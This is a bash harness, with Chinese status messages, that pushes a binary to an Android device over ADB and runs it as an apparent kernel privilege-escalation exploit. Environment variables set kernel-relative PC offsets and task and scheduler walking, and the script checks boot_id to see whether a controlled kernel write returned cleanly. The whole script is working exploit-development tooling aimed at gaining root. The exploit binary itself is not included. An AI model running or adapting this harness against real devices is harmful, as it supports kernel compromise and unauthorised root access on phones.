#!/bin/bash
ADB="adb -s 192.168.31.142:5555"; BIN=/tmp/glf.e8
for t in $(seq 1 30); do timeout 8 $ADB connect >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  [ -n "$U" ] && [ "$U" -gt 40 ] 2>/dev/null && break; sleep 8; done
[ -z "$U" ] && { echo "no device"; exit 1; }
timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
echo "md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
B0=$(timeout 20 $ADB shell 'cat /proc/sys/kernel/random/boot_id 2>/dev/null'|tr -d '\r'); echo "[boot_id 前]=$B0"
timeout 150 $ADB shell 'cd /data/local/tmp && rm -f gl12.log; G12_CLEAN1=1 G12_FAM2=1 G12_R1ONLY=1 G12_R1_PC_REL=0x2c4d990 G12_R1_RIGHT_REL=0x2ba5dc8 G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1 timeout 45 ./glfZ root > oY.txt 2>&1; echo rc=$?; tail -4 gl12.log 2>/dev/null' 2>&1|tail -6
sleep 5
U=$(timeout 20 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); echo "[uptime]=${U}s"
if [ -n "$U" ]; then B1=$(timeout 20 $ADB shell 'cat /proc/sys/kernel/random/boot_id 2>/dev/null'|tr -d '\r'); echo "[boot_id 后]=$B1"
  [ "$B0" != "$B1" ] && echo "✅✅ 读通道生效：受控写 + 干净返回 全成立" || echo "✗ boot_id 未变（但设备存活）"; fi
